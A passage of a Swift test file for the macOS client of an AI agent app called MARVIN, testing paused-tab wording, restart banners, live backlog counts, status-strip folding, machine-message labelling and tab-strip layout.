        runner.expect(SessionAttentionOrder.next(after: nil, in: [c("a", .idle), c("b", .working), c("d", .done)]), equals: nil, "nobody needs anything")
        runner.expect(SessionAttentionOrder.next(after: "a", in: [c("a", .needsYou(1)), c("b", .idle)]), equals: nil, "already there")
        runner.expect(SessionAttentionOrder.next(after: "b", in: [c("a", .needsYou(1)), c("b", .idle)]), equals: "a", "from elsewhere")
    }
}

runner.suite("session-restart-trace") {
    runner.test("the banner lists the interrupted sessions nobody has dismissed, in order") {
        runner.expect(SessionRestartTrace.pending(interrupted: ["a", "b", "c"], acknowledged: []), equals: ["a", "b", "c"], "all of them")
        runner.expect(SessionRestartTrace.pending(interrupted: ["a", "b", "c"], acknowledged: ["b"]), equals: ["a", "c"], "one dismissed")
        runner.expect(SessionRestartTrace.pending(interrupted: [], acknowledged: ["b"]), equals: [], "nothing interrupted, nothing to say")
        runner.expect(SessionRestartTrace.pending(interrupted: ["a", "a"], acknowledged: []), equals: ["a"], "a session is named once")
    }
    runner.test("a dismissal lasts only while the session stays interrupted") {
        runner.expect(SessionRestartTrace.stillAcknowledged(["a", "b"], interrupted: ["b", "c"]), equals: ["b"], "a has run again, so a new cut-off of a shows")
        runner.expect(SessionRestartTrace.stillAcknowledged([], interrupted: ["a"]), equals: [], "nothing to keep")
    }
    runner.test("the sentence counts, names and shortens") {
        runner.expect(SessionRestartTrace.message(titles: ["Page size limit"]), equals: "A restart cut off 1 turn: Page size limit.", "one")
        runner.expect(SessionRestartTrace.message(titles: ["A", "B", "C"]), equals: "A restart cut off 3 turns: A, B, C.", "several")
        runner.expect(SessionRestartTrace.message(titles: ["A", "B", "C", "D", "E", "F"]), equals: "A restart cut off 6 turns: A, B, C, D and 2 more.", "past the limit")
        runner.expect(SessionRestartTrace.message(titles: ["A", "B", "C", "D"]), equals: "A restart cut off 4 turns: A, B, C, D.", "exactly the limit")
        runner.expect(SessionRestartTrace.message(titles: []), equals: "", "nothing to say")
    }
}

// MARK: - Chat column, group C (UX review round 2: R2-05..09, R2-18, R2-19, S-02, S-05)

// MARK: - A tab that stopped at the limit of automatic turns (ADR-0130)

runner.suite("paused-tab") {
    typealias Item = SessionWatchRowWire.Attention
    func tab(open: Int? = nil, reason: String? = "refused", excerpt: String = "Not started: the background job \u{201C}nightly tests\u{201D}.",
             _ change: (inout SessionEntry) -> Void = { _ in }) -> SessionEntry {
        var e = SessionEntry(id: "s")
        e.attention = Item(kind: "chain-cap", excerpt: excerpt, since: "2026-12-30T20:00:00.000Z", reason: reason)
        e.plan = open.map { SessionPlanProgress(done: 2, total: 2 + $0, open: $0) }
        change(&e)
        return e
    }
    runner.test("the words say why it stopped and what is open") {
        runner.expect(PausedTab(tab(open: 3))?.headline, equals: "Paused after 8 automatic turns. 3 plan steps open.", "several")
        runner.expect(PausedTab(tab(open: 1))?.headline, equals: "Paused after 8 automatic turns. 1 plan step open.", "one")
        runner.expect(PausedTab(tab(open: 0))?.headline, equals: "Paused after 8 automatic turns.", "a plan that is done is not mentioned")
        runner.expect(PausedTab(tab())?.headline, equals: "Paused after 8 automatic turns.", "no plan")
        runner.expect(PausedTab(tab(open: 2, reason: "dropped"))?.headline,
                      equals: "Paused: a planned follow-up did not run. 2 plan steps open.", "it was not the limit")
        runner.expect(PausedTab(tab(reason: nil))?.headline, equals: "Paused after 8 automatic turns.", "an engine that gives no reason")
        runner.expect(PausedTab(tab { $0.plan = SessionPlanProgress(done: 1, total: 4) })?.openSteps, equals: 3, "an engine that does not count open steps")
    }
    runner.test("the second line is what did not start, and is not a repetition") {
        runner.expect(PausedTab(tab())?.detail, equals: "Not started: the background job \u{201C}nightly tests\u{201D}.", "what was refused")
        runner.expect(PausedTab(tab(open: 3, reason: "limit", excerpt: "The last automatic turn ended with plan steps open."))?.detail == nil, "the count said it")
        runner.expect(PausedTab(tab(reason: "limit", excerpt: "The last automatic turn ended with plan steps open."))?.detail,
                      equals: "The last automatic turn ended with plan steps open.", "without a count it is said")
        runner.expect(PausedTab(tab(excerpt: "  "))?.detail == nil, "nothing to say")
    }
    runner.test("only a tab that stands still because of it is paused") {
        runner.expect(PausedTab(SessionEntry(id: "x")) == nil, "nothing waits")
        runner.expect(PausedTab(tab { $0.attention = Item(kind: "prose-question", excerpt: "Shall I?") }) == nil, "a question wants an answer, not Continue")
        runner.expect(PausedTab(tab { $0.liveTurnId = "t" }) == nil, "it runs")
        runner.expect(PausedTab(tab { $0.closedAt = Date(timeIntervalSince1970: 1_800_000_000) }) == nil, "it is closed")
    }
    runner.test("the wire carries the reason, and a row without one still reads") {
        let json = #"{"rows":[{"marvinSessionId":"a","state":"awaiting-you","attention":{"kind":"chain-cap","excerpt":"x","since":"s","reason":"dropped"}},{"marvinSessionId":"b","state":"awaiting-you","attention":{"kind":"chain-cap","excerpt":"x","since":"s"}}]}"#
        struct Rows: Decodable { let rows: [SessionWatchRowWire] }
        let rows = (try? JSONDecoder().decode(Rows.self, from: Data(json.utf8)))?.rows ?? []
        runner.expect(rows.map(\.attention?.reason), equals: ["dropped", nil], "reason")
    }
    runner.test("a double click is one request, and a failure stays with the pause it belongs to") {
        let first = Item(kind: "chain-cap", excerpt: "x", since: "1"), later = Item(kind: "chain-cap", excerpt: "x", since: "2")
        var c = ContinueRequests()
        runner.expect(c.begin("s"), "the first click")
        runner.expect(!c.begin("s"), "the second click does nothing")
        runner.expect(c.begin("other"), "another tab is free")
        runner.expect(c.isBusy("s"), "busy")
        c.end("s", since: first.since, failure: "MARVIN's engine isn't reachable. Try again in a moment.")
        runner.expect(!c.isBusy("s"), "free again")
        runner.expect(c.failure("s", first), equals: "MARVIN's engine isn't reachable. Try again in a moment.", "said")
        runner.expect(c.failure("s", later) == nil, "a later pause did not fail")
        runner.expect(c.begin("s"), "tried again")
        runner.expect(c.failure("s", first) == nil, "a new try takes the old failure away")
        c.end("s", since: first.since, failure: nil)
        runner.expect(c.failure("s", first) == nil && !c.isBusy("s"), "it went on")
    }
    runner.test("the notification says that the tab is paused") {
        var p = TabNotificationPlanner()
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)
        let words = PausedTab(tab(open: 3))?.headline
        p.observe([TabObservation(id: "s", title: "Nightly tests", state: .working, outcome: nil)], now: t0)
        let after = TabObservation(id: "s", title: "Nightly tests", state: .needsYou(1), outcome: .completed, paused: words)
        p.observe([after], now: t0)
        let out = p.flush(now: t0.addingTimeInterval(3), current: [after], selectedId: nil, appIsFrontmost: false)
        runner.expect(out.map(\.body), equals: ["Paused after 8 automatic turns. 3 plan steps open."], "body")
    }
    runner.test("the number in the words is the engine's limit") {
        let engine = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("rust/followups/src/wakeups.rs")
        let source = (try? String(contentsOf: engine, encoding: .utf8)) ?? ""
        let line = source.split(separator: "\n").first { $0.contains("const MAX_CHAIN_DEPTH") } ?? ""
        runner.expect(line.contains("= \(PausedTab.limit);"), "\(line)")
    }
}

runner.suite("chat-status-strip") {
    func item(_ k: ChatStatusKind, _ line: String = "x", attention: Bool = false) -> ChatStatusItem {
        ChatStatusItem(kind: k, line: line, attention: attention)
    }
    runner.test("the kinds that ask something of the person are never folded") {
        for k in [ChatStatusKind.confirm, .closed, .interrupted, .stopped, .approvePlan, .decision, .pausedPlan, .scopeMet] {
            runner.expect(k.needsUser, "\(k) needs the user")
        }
        for k in [ChatStatusKind.plan, .job, .files, .backlog, .resetArmed] {
            runner.expect(!k.needsUser, "\(k) can fold")
        }
    }
    runner.test("split keeps needs-you items open in the order given, folds the rest in summary order") {
        let s = ChatStatusStrip.split([item(.backlog), item(.scopeMet), item(.files), item(.confirm), item(.job), item(.plan)])
        runner.expect(s.open.map(\.kind), equals: [.scopeMet, .confirm], "open, as given")
        runner.expect(s.folded.map(\.kind), equals: [.plan, .job, .files, .backlog], "folded: plan, job, files, backlog")
    }
    runner.test("a long wait leads the folded items so it is the first thing the summary says") {
        let s = ChatStatusStrip.split([item(.plan), item(.job, attention: true), item(.backlog)])
        runner.expect(s.folded.map(\.kind), equals: [.job, .plan, .backlog], "attention first")
    }
    runner.test("the summary is one line of the folded items' own words") {
        let folded = [item(.plan, "4/5 steps"), item(.job, "waiting on gate 3 min"), item(.files, "2 files"), item(.backlog, "325 parked")]
        runner.expect(ChatStatusStrip.summary(folded), equals: "4/5 steps \u{B7} waiting on gate 3 min \u{B7} 2 files \u{B7} 325 parked", "joined")
        runner.expect(ChatStatusStrip.summary([]), equals: "", "nothing folded")
    }
    runner.test("line wording: plan, job, files, backlog") {
        runner.expect(ChatStatusStrip.planLine(done: 4, total: 5), equals: "4/5 steps", "plan")
        runner.expect(ChatStatusStrip.planLine(done: 5, total: 5), equals: "plan complete", "complete")
        runner.expect(ChatStatusStrip.filesLine(1), equals: "1 file", "one file")
        runner.expect(ChatStatusStrip.filesLine(2), equals: "2 files", "files")
        runner.expect(ChatStatusStrip.backlogLine(325), equals: "325 parked", "backlog")
        let now = Date(timeIntervalSince1970: 3_000_000)
        runner.expect(ChatStatusStrip.jobLine(label: "gated commit", since: now.addingTimeInterval(-3 * 60), now: now), equals: "waiting on gated commit \u{B7} 3 min", "with a start")
        runner.expect(ChatStatusStrip.jobLine(label: "gated commit", since: nil, now: now), equals: "waiting on gated commit", "no start")
        runner.expect(ChatStatusStrip.jobLine(label: "Waiting on a job", since: now.addingTimeInterval(-3 * 60), now: now), equals: "waiting on a job \u{B7} 3 min", "the feed fallback label")
        let long = String(repeating: "word ", count: 20)
        let line = ChatStatusStrip.jobLine(label: long, since: nil, now: now)
        runner.expect(line.count <= 48, "a long label is cut: \(line.count)")
        runner.expect(line.hasSuffix("\u{2026}"), "and says so")
    }
    runner.test("collapsed by default once the stack would take a real share of the column; the person's choice wins") {
        runner.expect(ChatStatusStrip.startsCollapsed(columnHeight: 1030, foldedCount: 4), "four cards in a 1030 pt column")
        runner.expect(ChatStatusStrip.startsCollapsed(columnHeight: 1030, foldedCount: 3), "three cards")
        runner.expect(!ChatStatusStrip.startsCollapsed(columnHeight: 1030, foldedCount: 1), "one card fits")
        runner.expect(ChatStatusStrip.startsCollapsed(columnHeight: 500, foldedCount: 2), "short column")
        runner.expect(ChatStatusStrip.startsCollapsed(columnHeight: 0, foldedCount: 1), "unmeasured: collapsed")
        runner.expect(ChatStatusStrip.isExpanded(userChoice: true, columnHeight: 1030, foldedCount: 5), "opened by the person")
        runner.expect(!ChatStatusStrip.isExpanded(userChoice: false, columnHeight: 1600, foldedCount: 1), "closed by the person")
        runner.expect(!ChatStatusStrip.isExpanded(userChoice: nil, columnHeight: 1030, foldedCount: 5), "no choice: the default")
        runner.expect(!ChatStatusStrip.isExpanded(userChoice: nil, columnHeight: 1030, foldedCount: 0), "nothing to expand")
    }
}

// MARK: - the backlog count, live (ADR-0044 addendum, 2026-11-25)
//
// The chat's "N backlog items parked" strip read its number once and never
// again. One store now holds the project's counts; the sidecar says when they
// move (`backlog.changed`), and every surface reads the store.

private func backlogWire(_ rev: Int, _ reason: String, _ p: Int, _ o: Int, _ d: Int, _ done: Int, _ x: Int, _ b: Int) -> Data {
    Data(#"{"projectId":"p1","revision":\#(rev),"reason":"\#(reason)","counts":{"provisional":\#(p),"open":\#(o),"doing":\#(d),"done":\#(done),"dismissed":\#(x),"blocked":\#(b),"active":\#(p + o + d)}}"#.utf8)
}

runner.suite("backlog live count") {
    runner.test("the event decodes with every status and the blocked flag") {
        let e = BacklogFeedEvent.decode(name: "backlog.changed", data: backlogWire(7, "change", 2, 5, 1, 10, 3, 4))
        runner.expect(e, equals: .changed(projectId: "p1", revision: 7, isSnapshot: false,
                                          counts: BacklogStatusCounts(provisional: 2, open: 5, doing: 1, done: 10, dismissed: 3, blocked: 4)), "change")
        let s = BacklogFeedEvent.decode(name: "backlog.changed", data: backlogWire(0, "snapshot", 0, 1, 0, 0, 0, 0))
        runner.expect(s, equals: .changed(projectId: "p1", revision: 0, isSnapshot: true,
                                          counts: BacklogStatusCounts(open: 1)), "snapshot")
        runner.expect(BacklogFeedEvent.decode(name: "turn.ended", data: Data("{}".utf8)) == nil, "not ours")
        runner.expect(BacklogFeedEvent.decode(name: "backlog.changed", data: Data("{".utf8)) == nil, "malformed")
        runner.expect(BacklogFeedEvent.decode(name: "backlog.changed", data: Data(#"{"projectId":"p","revision":1,"reason":"change","counts":{"open":2}}"#.utf8)),
                      equals: .changed(projectId: "p", revision: 1, isSnapshot: false, counts: BacklogStatusCounts(open: 2)), "a sidecar that sends fewer fields reads the rest as zero")
    }

    runner.test("a frame exactly as the sidecar sent it (captured from the real announce route, 2026-11-25) lands in the state") {
        let frame = #"{"projectId":"private-var-tmp-proj","revision":3,"reason":"change","counts":{"provisional":1,"open":3,"doing":0,"done":1,"dismissed":0,"blocked":0,"active":4}}"#
        var st = BacklogLiveState()
        guard let e = BacklogFeedEvent.decode(name: "backlog.changed", data: Data(frame.utf8)) else {
            runner.expect(false, "the captured frame decodes")
            return
        }
        runner.expect(st.apply(e, project: "private-var-tmp-proj"), "applies")
        runner.expect(st.counts.active, equals: 4, "the strip's number")
        runner.expect(st.counts.scopeCounts, equals: BacklogCounts(open: 3, review: 1, resolved: 1), "the window's scopes")
    }

    runner.test("active is what the strip shows: provisional + open + doing, never the resolved") {
        let c = BacklogStatusCounts(provisional: 2, open: 5, doing: 1, done: 200, dismissed: 50, blocked: 9)
        runner.expect(c.active, equals: 8, "active")
        runner.expect(BacklogStatusCounts.zero.active, equals: 0, "zero")
    }

    runner.test("the window's scope counts come from the same numbers") {
        let c = BacklogStatusCounts(provisional: 2, open: 5, doing: 1, done: 10, dismissed: 3, blocked: 4)
        runner.expect(c.scopeCounts, equals: BacklogCounts(open: 6, review: 2, resolved: 13), "open = open + doing; review = provisional; resolved = done + dismissed")
        runner.expect(c.scopeCounts.open + c.scopeCounts.review, equals: c.active, "the two live scopes add up to the strip's number")
    }

    runner.test("a change replaces the counts and ticks the generation; an older one is dropped") {
        var st = BacklogLiveState()
        runner.expect(!st.hasData, "nothing yet")
        let a = st.apply(.changed(projectId: "p1", revision: 3, isSnapshot: true, counts: BacklogStatusCounts(open: 4)), project: "p1")
        runner.expect(a && st.counts.active == 4 && st.hasData, "snapshot applies")
        let g1 = st.generation
        runner.expect(st.apply(.changed(projectId: "p1", revision: 4, isSnapshot: false, counts: BacklogStatusCounts(open: 9)), project: "p1"), "newer change applies")
        runner.expect(st.counts.active, equals: 9, "nine")
        runner.expect(st.generation, equals: g1 + 1, "views watching the generation reload")
        runner.expect(!st.apply(.changed(projectId: "p1", revision: 4, isSnapshot: false, counts: BacklogStatusCounts(open: 1)), project: "p1"), "the same revision is not a new change")
        runner.expect(!st.apply(.changed(projectId: "p1", revision: 2, isSnapshot: false, counts: BacklogStatusCounts(open: 1)), project: "p1"), "an older one is dropped")
        runner.expect(st.counts.active, equals: 9, "still nine")
        runner.expect(st.generation, equals: g1 + 1, "no tick for a dropped event")
    }

    runner.test("a snapshot always applies and re-bases the revision: a restarted sidecar counts from zero again") {
        var st = BacklogLiveState()
        _ = st.apply(.changed(projectId: "p1", revision: 41, isSnapshot: false, counts: BacklogStatusCounts(open: 7)), project: "p1")
        runner.expect(st.apply(.changed(projectId: "p1", revision: 0, isSnapshot: true, counts: BacklogStatusCounts(open: 3)), project: "p1"), "snapshot after a restart")
        runner.expect(st.counts.active, equals: 3, "three")
        runner.expect(st.revision, equals: 0, "re-based")
        runner.expect(st.apply(.changed(projectId: "p1", revision: 1, isSnapshot: false, counts: BacklogStatusCounts(open: 4)), project: "p1"), "the first change of the new sidecar is not mistaken for an old one")
        runner.expect(st.counts.active, equals: 4, "four")
    }

    runner.test("another project's event is ignored") {
        var st = BacklogLiveState()
        runner.expect(!st.apply(.changed(projectId: "other", revision: 1, isSnapshot: false, counts: BacklogStatusCounts(open: 99)), project: "p1"), "wrong project")
        runner.expect(st.counts.active, equals: 0, "untouched")
        runner.expect(!st.apply(.changed(projectId: "p1", revision: 1, isSnapshot: false, counts: BacklogStatusCounts(open: 5)), project: nil), "no project loaded")
    }

    runner.test("a plain re-read (window back to the front) replaces the numbers whatever their revision") {
        var st = BacklogLiveState()
        _ = st.apply(.changed(projectId: "p1", revision: 41, isSnapshot: false, counts: BacklogStatusCounts(open: 7)), project: "p1")
        let g = st.generation
        runner.expect(st.adoptRead(BacklogStatusCounts(open: 2)), "differs")
        runner.expect(st.counts.active, equals: 2, "two")
        runner.expect(st.generation, equals: g + 1, "ticks")
        runner.expect(!st.adoptRead(BacklogStatusCounts(open: 2)), "the same numbers are not a change")
        runner.expect(st.generation, equals: g + 1, "no tick")
    }

    runner.test("reset forgets everything when the project changes") {
        var st = BacklogLiveState()
        _ = st.apply(.changed(projectId: "p1", revision: 3, isSnapshot: true, counts: BacklogStatusCounts(open: 4)), project: "p1")
        st.reset()
        runner.expect(!st.hasData && st.counts == .zero && st.revision == -1, "empty")
    }

    runner.test("what each surface says for a state") {
        runner.expect(BacklogSurface.chipText(active: 261), equals: "261 backlog items parked", "the strip's wording is unchanged")
        runner.expect(BacklogSurface.chipText(active: 1), equals: "1 backlog item parked", "singular")
        runner.expect(!BacklogSurface.showsChip(active: 0), "zero: no strip row, as before")
        runner.expect(BacklogSurface.showsChip(active: 1), "one")
    }

    runner.test("a burst of events reduces to the last one's numbers") {
        var st = BacklogLiveState()
        for (i, n) in [3, 4, 5, 4, 6].enumerated() {
            _ = st.apply(.changed(projectId: "p1", revision: i + 1, isSnapshot: false, counts: BacklogStatusCounts(open: n)), project: "p1")
        }
        runner.expect(st.counts.active, equals: 6, "six")
        runner.expect(st.revision, equals: 5, "revision")
    }
}

runner.suite("backlog count source guard") {
    let macosDir = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path
    runner.test("no view or model keeps its own copy of the backlog count") {
        let hits = BacklogCountSourceScan.violations(in: BacklogCountSourceScan.loadSources(macosDir: macosDir))
        runner.expect(hits.isEmpty, "a copy of the count outside BacklogLiveStore: \(hits.joined(separator: "; "))")
    }
    runner.test("the guard catches the shapes that caused the staleness") {
        func hits(_ text: String, file: String = "Fake.swift") -> [String] { BacklogCountSourceScan.violations(in: [file: text]) }
        runner.expect(!hits("    private(set) var backlogOpenCount: Int = 0").isEmpty, "a stored count")
        runner.expect(!hits("    backlogOpenCount = await BacklogService.shared.openCount(workDir: wd)").isEmpty, "an assignment from a one-time read")
        runner.expect(!hits("    let n = await BacklogService.shared.openCount(workDir: wd)").isEmpty, "a count read through the service")
        runner.expect(!hits("    @State private var parkedBacklogCount = 0").isEmpty, "a @State copy named for the backlog")
        runner.expect(!hits("    let items = try await BacklogService.shared.fetch(workDir: wd)\n    Text(\"\\(items.count) backlog items parked\")").isEmpty, "a count derived from a fetched list in a view")
        runner.expect(hits("    var backlogOpenCount: Int { BacklogLiveStore.shared.counts.active }").isEmpty, "a computed read of the store is the right shape")
        runner.expect(hits("    private(set) var counts = BacklogStatusCounts.zero", file: "BacklogLiveStore.swift").isEmpty, "the store itself holds it")
        runner.expect(hits("    if model.backlogOpenCount > 0 { }").isEmpty, "comparing is reading")
        runner.expect(hits("    let n = BacklogLiveStore.shared.counts.active").isEmpty, "reading the store")
        runner.expect(hits("    keywords: [\"todo\", \"parked\", \"backlog\"]").isEmpty, "the word alone is not a count")
        runner.expect(hits("    headline: \"Nothing parked\" // backlog").isEmpty, "a headline without a number")
        runner.expect(hits("    // backlogOpenCount = 0 used to live here").isEmpty, "a comment")
    }
}

runner.suite("scope-met-bar") {
    runner.test("Mark reviewed is the primary action; Review changes sits beside it only when there is a diff") {
        let withDiff = ScopeMetBar.layout(hasChanges: true)
        runner.expect(withDiff.primary, equals: [.markReviewed, .reviewChanges], "with a diff")
        let without = ScopeMetBar.layout(hasChanges: false)
        runner.expect(without.primary, equals: [.markReviewed], "no diff")
    }
    runner.test("the housekeeping chips move to the menu in both layouts") {
        runner.expect(ScopeMetBar.layout(hasChanges: true).menu, equals: [.saveNote, .startFresh, .auditSession], "menu")
        runner.expect(ScopeMetBar.layout(hasChanges: false).menu, equals: [.saveNote, .startFresh, .auditSession], "menu, no diff")
    }
    runner.test("Scope met is the state word; reviewed says so") {
        runner.expect(ScopeMetBar.title(reviewed: false), equals: "Scope met", "open")
        runner.expect(ScopeMetBar.title(reviewed: true), equals: "Scope met \u{B7} reviewed", "reviewed")
    }
}

runner.suite("plan-step-title") {
    runner.test("a bold lead is the title") {
        runner.expect(PlanStepTitle.lead("**Make the lane's width a setting.** Default 1, read where the waiting is reaped."), equals: "Make the lane's width a setting.", "bold lead")
    }
    runner.test("otherwise the first sentence, not the paragraph") {
        runner.expect(PlanStepTitle.lead("Keep every protection the single lane gave. Two suites must not share a build directory."), equals: "Keep every protection the single lane gave.", "first sentence")
        runner.expect(PlanStepTitle.lead("Tests first\nseen failing"), equals: "Tests first", "first line")
    }
    runner.test("a sentence is not cut at a dot inside a name or a number") {
        runner.expect(PlanStepTitle.lead("Edit session-watch.ts and add 3.5 s to the budget. Then run it."), equals: "Edit session-watch.ts and add 3.5 s to the budget.", "dots in names")
    }
    runner.test("a long title is cut at a word with an ellipsis") {
        let t = PlanStepTitle.lead(String(repeating: "alpha ", count: 40), maxLength: 40)
        runner.expect(t.count <= 40, "length \(t.count)")
        runner.expect(t.hasSuffix("\u{2026}"), "ellipsis")
        runner.expect(!t.dropLast().hasSuffix("alph"), "not mid-word")
    }
    runner.test("short text is unchanged") {
        runner.expect(PlanStepTitle.lead("Wire the gate"), equals: "Wire the gate", "short")
    }
}

runner.suite("machine-message") {
    let wakeup = "[scheduled wakeup \u{2014} background job done: gated docs commit]\n\nA background job you started earlier has finished.\n\nCommand: `git commit -m x`\nResult: exit code 0\n\nLast output:\n```\nrc=0\n```\n\nIt succeeded \u{2014} continue the work that depended on it, or report completion to the user."
    runner.test("a finished background job is labelled system, not you, with its exit code") {
        let m = MachineMessage.classify(wakeup)
        runner.expect(m?.label, equals: "system \u{B7} job finished", "label")
        runner.expect(m?.headline, equals: "gated docs commit \u{B7} exit code 0", "headline")
        runner.expect(m?.detail.contains("Last output") == true, "the full text stays available")
    }
    runner.test("a failed job says failed") {
        let failed = "[scheduled wakeup \u{2014} background job done: tests]\n\nA background job you started earlier has finished.\n\nCommand: `mvn test`\nResult: exit code 1\n\nIt did NOT succeed \u{2014} read the output."
        let m = MachineMessage.classify(failed)
        runner.expect(m?.label, equals: "system \u{B7} job failed", "label")
        runner.expect(m?.headline, equals: "tests \u{B7} exit code 1", "headline")
        let killed = "[scheduled wakeup \u{2014} background job done: build]\n\nA background job you started earlier has finished.\n\nCommand: `x`\nResult: killed by signal SIGKILL\n\nIt did NOT succeed"
        runner.expect(MachineMessage.classify(killed)?.headline, equals: "build \u{B7} killed by signal SIGKILL", "signal")
    }
    runner.test("stopped and cut-off jobs, and a plain wakeup") {
        runner.expect(MachineMessage.classify("[scheduled wakeup \u{2014} background job stopped: build]\n\nA background job you started earlier was stopped before it finished.")?.label, equals: "system \u{B7} job stopped", "stopped")
        runner.expect(MachineMessage.classify("[scheduled wakeup \u{2014} background job interrupted: build]\n\nA background job you started earlier was cut off when MARVIN restarted.")?.label, equals: "system \u{B7} job cut off", "cut off")
        let plain = MachineMessage.classify("[scheduled wakeup \u{2014} check the CI run]\n\nCheck whether the pipeline is green.")
        runner.expect(plain?.label, equals: "system \u{B7} wakeup", "wakeup")
        runner.expect(plain?.headline, equals: "check the CI run", "reason")
    }
    runner.test("a job report without the wakeup prefix is still a machine line") {
        runner.expect(MachineMessage.classify("A background job you started earlier has finished.\n\nCommand: `x`\nResult: exit code 0")?.label, equals: "system \u{B7} job finished", "bare")
    }
    runner.test("the engine says who wrote a line, whatever its words are") {
        let resumed = MachineMessage.of("Go on where the restart cut you off.\nThen report.", author: "runtime")
        runner.expect([resumed?.label, resumed?.headline], equals: ["system", "Go on where the restart cut you off."], "MARVIN's own")
        runner.expect(resumed?.detail.contains("Then report.") == true, "all of it is there")
        runner.expect(MachineMessage.of(wakeup, author: "runtime")?.label, equals: "system \u{B7} job finished", "a known form keeps its words")
        runner.expect(MachineMessage.of(wakeup, author: "external")?.label, equals: "another program", "another program cannot look like MARVIN")
        runner.expect(MachineMessage.of("please run the tests", author: nil) == nil, "the user's")
        runner.expect(MachineMessage.of(wakeup, author: nil)?.label, equals: "system \u{B7} job finished", "a transcript from before")
        runner.expect(MachineMessage.of("x", author: "moon")?.label, equals: "not from you", "an author this version does not know")
        runner.expect(MachineMessage.of(" ", author: "runtime")?.headline, equals: "No text", "nothing in it")
    }
    runner.test("what the person typed is never classified") {
        runner.expect(MachineMessage.classify("please run the tests") == nil, "plain")
        runner.expect(MachineMessage.classify("[queued while you were working] fix the typo") == nil, "queued user text is theirs")
        runner.expect(MachineMessage.classify("\u{25B6} Continuing") == nil, "a control action")
        runner.expect(MachineMessage.classify("Can you explain what [scheduled wakeup \u{2014} x] means?") == nil, "mid-sentence")
    }
}

runner.suite("friendly-date") {
    var utc = Calendar(identifier: .gregorian)
    utc.timeZone = TimeZone(identifier: "UTC")!
    let now = ISO8601DateFormatter().date(from: "2026-11-24T20:30:00Z")!
    runner.test("the sidecar's fractional seconds parse (R2-19: this returned the raw string)") {
        runner.expect(FriendlyDate.parse("2026-11-24T16:30:45.057Z") != nil, "with .057Z")
        runner.expect(FriendlyDate.parse("2026-11-24T16:30:45Z") != nil, "without")
        runner.expect(FriendlyDate.parse("2026-11-24T16:30:45.057+02:00") != nil, "offset")
        runner.expect(FriendlyDate.parse("not a date") == nil, "garbage")
    }
    runner.test("short: time today, month/day before, raw only when it cannot parse") {
        runner.expect(FriendlyDate.short("2026-11-24T16:30:45.057Z", now: now, calendar: utc), equals: "16:30", "today")
        runner.expect(FriendlyDate.short("2026-11-23T16:30:45.057Z", now: now, calendar: utc), equals: "11/23", "yesterday")
        runner.expect(FriendlyDate.short("garbage", now: now, calendar: utc), equals: "garbage", "raw")
    }
    runner.test("last active reads as a time and an age, never an ISO string") {
        runner.expect(FriendlyDate.lastActive("2026-11-24T16:30:45.057Z", now: now, calendar: utc), equals: "16:30 (3 h 59 min ago)", "today")
        runner.expect(FriendlyDate.lastActive("2026-11-24T20:29:50.000Z", now: now, calendar: utc), equals: "20:29 (<1 min ago)", "just now")
        runner.expect(FriendlyDate.lastActive("2026-11-22T10:00:00.000Z", now: now, calendar: utc), equals: "11/22 (2 d 10 h ago)", "days")
        runner.expect(!FriendlyDate.lastActive("2026-11-24T16:30:45.057Z", now: now, calendar: utc).contains("T16"), "no raw")
    }
}

runner.suite("tab-strip-scroll") {
    // 8 tabs of 128 pt, 4 pt apart, 8 pt inset; a viewport of 520 pt.
    func reveal(_ i: Int, offset: CGFloat, viewport: CGFloat = 520) -> TabStripScroll.Reveal {
        TabStripScroll.reveal(index: i, tabWidth: 128, spacing: 4, leadingInset: 8, contentOffset: offset, viewportWidth: viewport)
    }
    runner.test("a tab that is fully visible does not move the strip (R2-18: the strip slid under the pointer)") {
        runner.expect(reveal(0, offset: 0), equals: .none, "first")
        runner.expect(reveal(2, offset: 0), equals: .none, "third, fully inside")
    }
    runner.test("a tab cut off on the right is brought in from the right edge, by the least needed") {
        runner.expect(reveal(3, offset: 0), equals: .trailing, "cut on the right")
        runner.expect(reveal(6, offset: 0), equals: .trailing, "far right")
    }
    runner.test("a tab cut off on the left is brought in from the left edge") {
        runner.expect(reveal(0, offset: 100), equals: .leading, "first, scrolled past")
        runner.expect(reveal(1, offset: 141), equals: .leading, "one point of the second hidden")
    }
    runner.test("a tab exactly in view stays; a hair of tolerance is not a scroll") {
        runner.expect(reveal(3, offset: 12), equals: .none, "right edge exactly at 532 = 12 + 520")
        runner.expect(reveal(1, offset: 140), equals: .none, "left edge exactly at 140")
    }
    runner.test("no measured viewport, no scroll") {
        runner.expect(reveal(5, offset: 0, viewport: 0), equals: .none, "unmeasured")
    }
}

runner.suite("tab-strip-glyph") {
    let now = Date(timeIntervalSince1970: 4_000_000)
    runner.test("a waiting tab turns amber at the pane's threshold, not before") {
        let justUnder = now.addingTimeInterval(-(SessionWait.longAfter - 1))
        let atIt = now.addingTimeInterval(-SessionWait.longAfter)
        runner.expect(TabStripGlyph.tone(.waiting, waitingSince: justUnder, now: now), equals: .neutral, "14 min 59 s")
        runner.expect(TabStripGlyph.tone(.waiting, waitingSince: atIt, now: now), equals: .amber, "15 min")
        runner.expect(TabStripGlyph.tone(.waiting, waitingSince: nil, now: now), equals: .neutral, "no start known")
    }
    runner.test("finished-not-reviewed is blue; done is quiet; the rest keep their hue") {
        runner.expect(TabStripGlyph.tone(.finished, waitingSince: nil, now: now), equals: .blue, "finished")
        runner.expect(TabStripGlyph.tone(.done, waitingSince: nil, now: now), equals: .muted, "done")
        runner.expect(TabStripGlyph.tone(.needsYou(1), waitingSince: nil, now: now), equals: .amber, "needs you")
        runner.expect(TabStripGlyph.tone(.failed, waitingSince: nil, now: now), equals: .failed, "failed")
        runner.expect(TabStripGlyph.tone(.working, waitingSince: nil, now: now), equals: .working, "working")
        runner.expect(TabStripGlyph.tone(.draft, waitingSince: nil, now: now), equals: .draft, "draft")
    }
}

runner.suite("chip-text") {
    runner.test("a chip label is cut at a word with an ellipsis, never mid-word (S-05)") {
        let label = "own branch \u{B7} docs cleanup t54 read of the unopened c"
        let fit = ChipText.fit(label, maxLength: 32)
        runner.expect(fit.count <= 32, "length \(fit.count)")
        runner.expect(fit.hasSuffix("\u{2026}"), "ellipsis")
        runner.expect(!fit.contains("unopened c\u{2026}"), "not mid-word")
        runner.expect(ChipText.fit("shared", maxLength: 32), equals: "shared", "short is unchanged")
        runner.expect(ChipText.fit(String(repeating: "x", count: 60), maxLength: 20).count <= 20, "one long word is still cut")
